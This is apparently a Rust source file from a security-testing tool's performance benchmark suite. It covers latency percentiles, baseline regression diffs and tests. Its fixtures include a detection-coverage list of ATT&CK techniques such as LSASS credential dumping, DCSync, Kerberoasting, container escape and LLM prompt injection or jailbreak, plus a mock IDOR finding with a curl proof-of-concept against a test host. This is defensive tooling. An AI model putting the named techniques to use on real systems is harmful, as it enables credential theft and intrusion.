pub struct PerfMetricSample {
    pub name: String,
    pub iterations: usize,
    pub min_us: u64,
    pub p50_us: u64,
    pub p95_us: u64,
    pub p99_us: u64,
    pub max_us: u64,
    pub mean_us: f64,
    pub ops_per_sec: f64,
    pub budget_p95_us: u64,
    pub budget_median_us: u64,
    pub passed_budget: bool,
    pub work_checksum: u64,
}

/// Versioned report capturing all performance benchmark samples for a suite run.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PerfSuiteReport {
    pub schema_version: String,
    pub suite_name: String,
    pub all_passed: bool,
    pub samples: Vec<PerfMetricSample>,
}

/// Per-benchmark latency comparison between a baseline and current `PerfSuiteReport`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PerfRegressionEntry {
    pub name: String,
    pub baseline_p50_us: u64,
    pub current_p50_us: u64,
    pub baseline_p95_us: u64,
    pub current_p95_us: u64,
    pub p50_delta_pct: f64,
    pub p95_delta_pct: f64,
    pub regressed: bool,
    pub reason: Option<String>,
}

/// Deterministic baseline-vs-current performance regression diff across a full benchmark suite.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PerfRegressionDiff {
    pub max_regression_pct: f64,
    pub has_regression: bool,
    pub missing_benchmarks: Vec<String>,
    pub entries: Vec<PerfRegressionEntry>,
}

/// Compute the exact nearest-rank percentile (`pct` clamped to `0..=100`) on a sorted slice of
/// microsecond latency samples. Returns `0` for an empty slice without overflow.
#[must_use]
pub fn compute_percentile_us(sorted_samples: &[u64], pct: u8) -> u64 {
    let n = sorted_samples.len();
    if n == 0 {
        return 0;
    }
    let clamped_pct = pct.min(100);
    if clamped_pct == 0 {
        return sorted_samples.first().copied().unwrap_or(0);
    }
    let rank = (n as u128)
        .saturating_mul(u128::from(clamped_pct))
        .saturating_add(99)
        / 100;
    let idx = usize::try_from(rank.saturating_sub(1))
        .unwrap_or(n - 1)
        .min(n - 1);
    sorted_samples.get(idx).copied().unwrap_or(0)
}

/// Execute a deterministic performance benchmark with warmup, per-iteration timing,
/// `std::hint::black_box` anti-DCE checksum accumulation, and latency/throughput budget evaluation.
#[must_use]
pub fn run_perf_benchmark<F>(spec: &PerfBudgetSpec, mut work: F) -> PerfMetricSample
where
    F: FnMut(usize) -> u64,
{
    let iterations = spec.iterations.clamp(1, MAX_PERF_ITERATIONS);
    let warmup_iterations = spec.warmup_iterations.min(MAX_PERF_WARMUP_ITERATIONS);

    for i in 0..warmup_iterations {
        let _ = black_box(work(black_box(i)));
    }

    let mut samples_us = Vec::with_capacity(iterations);
    let mut total_elapsed_ns: u128 = 0;
    let mut work_checksum: u64 = 0;

    for i in 0..iterations {
        let start = Instant::now();
        let output = black_box(work(black_box(i)));
        let elapsed = start.elapsed();

        work_checksum = black_box(work_checksum.wrapping_add(output));
        total_elapsed_ns = total_elapsed_ns.saturating_add(elapsed.as_nanos());
        let elapsed_us = u64::try_from(elapsed.as_micros()).unwrap_or(u64::MAX);
        samples_us.push(elapsed_us);
    }

    samples_us.sort_unstable();

    let min_us = samples_us.first().copied().unwrap_or(0);
    let max_us = samples_us.last().copied().unwrap_or(0);
    let p50_us = compute_percentile_us(&samples_us, 50);
    let p95_us = compute_percentile_us(&samples_us, 95);
    let p99_us = compute_percentile_us(&samples_us, 99);

    let sum_us: u128 = samples_us.iter().map(|&v| u128::from(v)).sum();
    let mean_us = sum_us as f64 / iterations as f64;

    // Clamp total elapsed nanoseconds to at least 1 ns so sub-microsecond workloads can never
    // divide by zero or produce NaN/infinity.
    let effective_ns = total_elapsed_ns.max(1);
    let ops_per_sec = (iterations as f64) / (effective_ns as f64 / 1_000_000_000.0);

    let passed_budget = p95_us <= spec.max_p95_us
        && p50_us <= spec.max_median_us
        && spec.min_ops_per_sec.is_finite()
        && ops_per_sec.is_finite()
        && ops_per_sec >= spec.min_ops_per_sec;

    PerfMetricSample {
        name: spec.name.clone(),
        iterations,
        min_us,
        p50_us,
        p95_us,
        p99_us,
        max_us,
        mean_us,
        ops_per_sec,
        budget_p95_us: spec.max_p95_us,
        budget_median_us: spec.max_median_us,
        passed_budget,
        work_checksum,
    }
}

fn evaluate_latency_delta(
    baseline_us: u64,
    current_us: u64,
    max_regression_pct: f64,
) -> (f64, bool) {
    if baseline_us == 0 {
        if current_us <= ZERO_BASELINE_NOISE_FLOOR_US {
            (0.0, false)
        } else {
            let delta_pct = (current_us as f64 / ZERO_BASELINE_NOISE_FLOOR_US as f64) * 100.0;
            (delta_pct, true)
        }
    } else {
        let delta_pct = ((current_us as f64 - baseline_us as f64) / baseline_us as f64) * 100.0;
        let regressed = current_us > baseline_us && delta_pct > max_regression_pct;
        (delta_pct, regressed)
    }
}

/// Deterministically compare a current `PerfSuiteReport` against a stored baseline report.
///
/// Invalid (`NaN`, infinite, or negative) `max_regression_pct` values fail closed by clamping
/// to `0.0`. Zero-microsecond baselines tolerate up to `ZERO_BASELINE_NOISE_FLOOR_US` (50 us)
/// without producing `NaN` or `inf`, and any baseline benchmark absent from `current` is flagged
/// in `missing_benchmarks`.
#[must_use]
pub fn compare_perf_baselines(
    baseline: &PerfSuiteReport,
    current: &PerfSuiteReport,
    max_regression_pct: f64,
) -> PerfRegressionDiff {
    let safe_max_regression_pct = if max_regression_pct.is_finite() && max_regression_pct >= 0.0 {
        max_regression_pct
    } else {
        0.0
    };

    let baseline_map: BTreeMap<&str, &PerfMetricSample> = baseline
        .samples
        .iter()
        .map(|s| (s.name.as_str(), s))
        .collect();
    let current_map: BTreeMap<&str, &PerfMetricSample> = current
        .samples
        .iter()
        .map(|s| (s.name.as_str(), s))
        .collect();

    let mut missing_benchmarks = Vec::new();
    let mut entries = Vec::new();

    for (&name, &base) in &baseline_map {
        let Some(&cur) = current_map.get(name) else {
            missing_benchmarks.push(name.to_string());
            continue;
        };

        let (p50_delta_pct, p50_regressed) =
            evaluate_latency_delta(base.p50_us, cur.p50_us, safe_max_regression_pct);
        let (p95_delta_pct, p95_regressed) =
            evaluate_latency_delta(base.p95_us, cur.p95_us, safe_max_regression_pct);

        let regressed = p50_regressed || p95_regressed;
        let reason = if regressed {
            let mut parts = Vec::new();
            if p50_regressed {
                if base.p50_us == 0 {
                    parts.push(format!(
                        "p50 regressed from 0us to {}us (exceeds {ZERO_BASELINE_NOISE_FLOOR_US}us noise floor)",
                        cur.p50_us
                    ));
                } else {
                    parts.push(format!(
                        "p50 regressed +{p50_delta_pct:.2}% ({}us -> {}us, max +{safe_max_regression_pct:.2}%)",
                        base.p50_us, cur.p50_us
                    ));
                }
            }
            if p95_regressed {
                if base.p95_us == 0 {
                    parts.push(format!(
                        "p95 regressed from 0us to {}us (exceeds {ZERO_BASELINE_NOISE_FLOOR_US}us noise floor)",
                        cur.p95_us
                    ));
                } else {
                    parts.push(format!(
                        "p95 regressed +{p95_delta_pct:.2}% ({}us -> {}us, max +{safe_max_regression_pct:.2}%)",
                        base.p95_us, cur.p95_us
                    ));
                }
            }
            Some(parts.join("; "))
        } else {
            None
        };

        entries.push(PerfRegressionEntry {
            name: name.to_string(),
            baseline_p50_us: base.p50_us,
            current_p50_us: cur.p50_us,
            baseline_p95_us: base.p95_us,
            current_p95_us: cur.p95_us,
            p50_delta_pct,
            p95_delta_pct,
            regressed,
            reason,
        });
    }

    let has_regression = !missing_benchmarks.is_empty() || entries.iter().any(|e| e.regressed);

    PerfRegressionDiff {
        max_regression_pct: safe_max_regression_pct,
        has_regression,
        missing_benchmarks,
        entries,
    }
}

/// Run the core Penta performance & scalability regression benchmark suite covering:
/// 1. CycloneDX 1.6 CBOM cryptographic inventory & PQC readiness analysis,
/// 2. MITRE ATT&CK / ATLAS <-> D3FEND purple-team coverage correlation & Sigma stub synthesis,
/// 3. `WorkspaceStore` in-memory SQLite finding upsert, listing, and FTS5 traffic search.
#[must_use]
pub fn run_core_perf_suite() -> PerfSuiteReport {
    let cbom_payload = "\
        ssl_protocols TLSv1.3 TLS 1.1;\n\
        ssl_ecdh_curve X25519MLKEM768;\n\
        ssl_ciphers AES-256-GCM:3DES:RC4;\n\
        signing_algorithm = ML-DSA-65;\n\
        backup_signature = SLH-DSA-SHA2-128s;\n\
        tls_key = RSA-2048;\n\
        ssh_host_key = Ed25519;\n\
        legacy_digest = MD5;\n\
        audit_hash = SHA-1;\n";

    let cbom_spec = PerfBudgetSpec {
        name: "cbom_cyclonedx_1_6_generation".to_string(),
        iterations: 40,
        warmup_iterations: 5,
        max_p95_us: 250_000,
        max_median_us: 100_000,
        min_ops_per_sec: 5.0,
    };
    let cbom_sample = run_perf_benchmark(&cbom_spec, |iter| {
        let loc = format!("deploy/nginx-{}.conf", iter % 4);
        let report = analyze_cbom_text(cbom_payload, &loc);
        let comp_count = report
            .cyclonedx_json
            .get("components")
            .and_then(serde_json::Value::as_array)
            .map_or(0, Vec::len);
        (report.total_crypto_assets as u64)
            .wrapping_add(comp_count as u64)
            .wrapping_add(report.pqc_ready_count as u64)
            .wrapping_add(report.deprecated_weak_count as u64)
    });

    let purple_observations: &[(&str, &str, DetectionOutcome)] = &[
        (
            "T1190",
            "Exploit Public-Facing Application",
            DetectionOutcome::Detected,
        ),
        (
            "T1003.001",
            "OS Credential Dumping: LSASS Memory",
            DetectionOutcome::Detected,
        ),
        (
            "T1003.006",
            "OS Credential Dumping: DCSync",
            DetectionOutcome::BlindSpot,
        ),
        (
            "T1552.001",
            "Unsecured Credentials: Credentials In Files",
            DetectionOutcome::Logged,
        ),
        ("T1558.003", "Kerberoasting", DetectionOutcome::BlindSpot),
        (
            "T1649",
            "Steal or Forge Authentication Certificates (ADCS)",
            DetectionOutcome::BlindSpot,
        ),
        (
            "T1078.004",
            "Valid Accounts: Cloud Accounts",
            DetectionOutcome::Detected,
        ),
        (
            "T1609",
            "Container Administration Command",
            DetectionOutcome::Logged,
        ),
        ("T1611", "Escape to Host", DetectionOutcome::BlindSpot),
        (
            "T1195.002",
            "Supply Chain Compromise: Software Supply Chain",
            DetectionOutcome::Detected,
        ),
        (
            "AML.T0051",
            "LLM Prompt Injection",
            DetectionOutcome::BlindSpot,
        ),
        ("AML.T0054", "LLM Jailbreak", DetectionOutcome::Logged),
    ];

    let purple_spec = PerfBudgetSpec {
        name: "attack_d3fend_purple_correlation".to_string(),
        iterations: 40,
        warmup_iterations: 5,
        max_p95_us: 250_000,
        max_median_us: 100_000,
        min_ops_per_sec: 5.0,
    };
    let purple_sample = run_perf_benchmark(&purple_spec, |iter| {
        let report = evaluate_purple_coverage(purple_observations);
        let sigma_bytes: u64 = report
            .entries
            .iter()
            .filter_map(|e| e.sigma_rule_stub.as_ref())
            .map(|s| s.len() as u64)
            .sum();
        let d3fend_bytes: u64 = report
            .entries
            .iter()
            .map(|e| e.d3fend_countermeasure.len() as u64)
            .sum();
        (report.total_tested as u64)
            .wrapping_add(report.blind_spots as u64)
            .wrapping_add(sigma_bytes)
            .wrapping_add(d3fend_bytes)
            .wrapping_add((iter as u64) & 1)
    });

    let store_spec = PerfBudgetSpec {
        name: "workspace_store_findings_and_fts".to_string(),
        iterations: 30,
        warmup_iterations: 3,
        max_p95_us: 250_000,
        max_median_us: 100_000,
        min_ops_per_sec: 5.0,
    };
    let store_opt = WorkspaceStore::open_in_memory().ok();
    if let Some(ref store) = store_opt {
        for seed in 0..8i64 {
            let record = TrafficRecord {
                id: 0,
                timestamp_ms: 1_700_000_000_000 + seed,
                method: "GET".to_string(),
                host: "api.perf.local".to_string(),
                path: format!("/api/v1/invoices/{seed}"),
                status_code: 200,
                request_blob_hash: None,
                response_blob_hash: None,
                request_headers_json: r#"{"accept":"application/json"}"#.to_string(),
                response_headers_json: r#"{"content-type":"application/json"}"#.to_string(),
                ..TrafficRecord::default()
            };
            let req_body = format!(r#"{{"invoice_id":{seed},"actor":"alice"}}"#);
            let resp_body = format!(
                r#"{{"invoice_id":{seed},"owner":"bob","marker":"idor_perf_token_{seed}"}}"#
            );
            let _ = store.record_traffic_with_fts(&record, &req_body, &resp_body);
        }
    }
    let store_sample = run_perf_benchmark(&store_spec, |iter| {
        let Some(ref store) = store_opt else {
            return 0;
        };
        let slot = iter % 16;
        let finding = FindingRecord {
            id: format!("PERF-F-{slot:02}"),
            title: format!("IDOR on /api/v1/invoices/{slot}"),
            severity: "high".to_string(),
            vuln_class: "CWE-639".to_string(),
            status: "verified".to_string(),
            asset_id: Some(format!("endpoint:/api/v1/invoices/{slot}")),
            traffic_id: None,
            summary: "Cross-tenant invoice exposure verified during perf benchmark.".to_string(),
            poc_script: Some(format!(
                "curl -s https://api.perf.local/api/v1/invoices/{slot}"
            )),
            created_at_ms: 1_700_000_000_000 + (iter as i64),
        };
        let upserted = u64::from(store.upsert_finding(&finding).is_ok());
        let listed = store.list_findings().map_or(0, |rows| rows.len() as u64);
        let fts_hits = store
            .search_traffic_fts("idor_perf_token_0", 10)
            .map_or(0, |hits| hits.len() as u64);
        upserted.wrapping_add(listed).wrapping_add(fts_hits)
    });

    let samples = vec![cbom_sample, purple_sample, store_sample];
    let all_passed = samples.iter().all(|s| s.passed_budget);

    PerfSuiteReport {
        schema_version: PERF_SCHEMA_VERSION.to_string(),
        suite_name: "penta-core-perf-suite".to_string(),
        all_passed,
        samples,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn regression_benchmark_passes_all_checks_and_is_deterministic() {
        let rep = run_regression_benchmark().await;
        assert!(rep.all_passed, "failed benchmark checks: {:?}", rep.checks);
        assert_eq!(rep.passed_checks, 6);
        assert_eq!(rep.failed_checks, 0);
        assert!(rep.all_deterministic);
        assert!(rep.budget_satisfied);
        assert_eq!(rep.macro_f1, Some(1.0));
        for check in &rep.checks {
            assert!(check.deterministic, "check {} non-deterministic", check.id);
            assert!(check.within_latency_budget);
        }
    }

    #[test]
    fn classification_metrics_handles_edge_cases() {
        let perfect = ClassificationMetrics::from_counts(5, 0, 5, 0);
        assert_eq!(perfect.precision, 1.0);
        assert_eq!(perfect.recall, 1.0);
        assert_eq!(perfect.f1_score, 1.0);

        let all_fn = ClassificationMetrics::from_counts(0, 0, 4, 3);
        assert_eq!(all_fn.precision, 0.0);
        assert_eq!(all_fn.recall, 0.0);
        assert_eq!(all_fn.f1_score, 0.0);

        let mixed = ClassificationMetrics::from_counts(3, 1, 2, 1);
        assert!((mixed.precision - 0.75).abs() < 1e-9);
        assert!((mixed.recall - 0.75).abs() < 1e-9);
        assert!((mixed.f1_score - 0.75).abs() < 1e-9);
    }

    #[tokio::test]
    async fn baseline_comparison_passes_on_clean_run_and_flags_all_regression_types() {
        let baseline_run = run_regression_benchmark().await;
        let baseline = BenchmarkBaseline::from_report("golden-v1", &baseline_run);

        let clean_run = run_regression_benchmark().await;
        let clean_cmp = compare_against_baseline(&baseline, &clean_run);
        assert!(
            !clean_cmp.regressed,
            "clean run should not regress: {:?}",
            clean_cmp.findings
        );

        // Mutate a cloned report to inject F1 drop, new FN, latency spike, context overflow,
        // broken determinism, and a missing check.
        let mut degraded = clean_run.clone();
        if let Some(c2) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-02") {
            c2.metrics = Some(ClassificationMetrics::from_counts(4, 1, 4, 2));
            c2.passed = false;
        }
        if let Some(c4) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-04") {
            c4.context_bytes = Some(DEFAULT_MAX_CONTEXT_BYTES + 1024);
            c4.duration_ms = DEFAULT_MAX_LATENCY_MS + 500;
            c4.within_latency_budget = false;
        }
        if let Some(c6) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-06") {
            c6.deterministic = false;
        }
        degraded.checks.retain(|c| c.id != "BENCH-05");

        let cmp = compare_against_baseline(&baseline, &degraded);
        assert!(cmp.regressed);
        let kinds: Vec<RegressionKind> = cmp.findings.iter().map(|f| f.kind).collect();
        assert!(kinds.contains(&RegressionKind::F1Drop));
        assert!(kinds.contains(&RegressionKind::NewFalseNegative));
        assert!(kinds.contains(&RegressionKind::CheckFailed));
        assert!(kinds.contains(&RegressionKind::LatencyRegression));
        assert!(kinds.contains(&RegressionKind::ContextBudgetExceeded));
        assert!(kinds.contains(&RegressionKind::DeterminismBroken));
        assert!(kinds.contains(&RegressionKind::MissingCheck));
    }

    #[tokio::test]
    async fn tight_context_byte_budget_gate_fails_distiller_check() {
        let tight = BenchmarkBudget {
            max_latency_ms: DEFAULT_MAX_LATENCY_MS,
            max_context_bytes: 128,
            min_f1_score: DEFAULT_MIN_F1_SCORE,
        };
        let rep = run_regression_benchmark_with_budget(&tight).await;
        assert!(!rep.all_passed);
        assert!(!rep.budget_satisfied);
        let distiller = rep.checks.iter().find(|c| c.id == "BENCH-04");
        assert!(distiller.is_some_and(|c| !c.passed));
    }
}
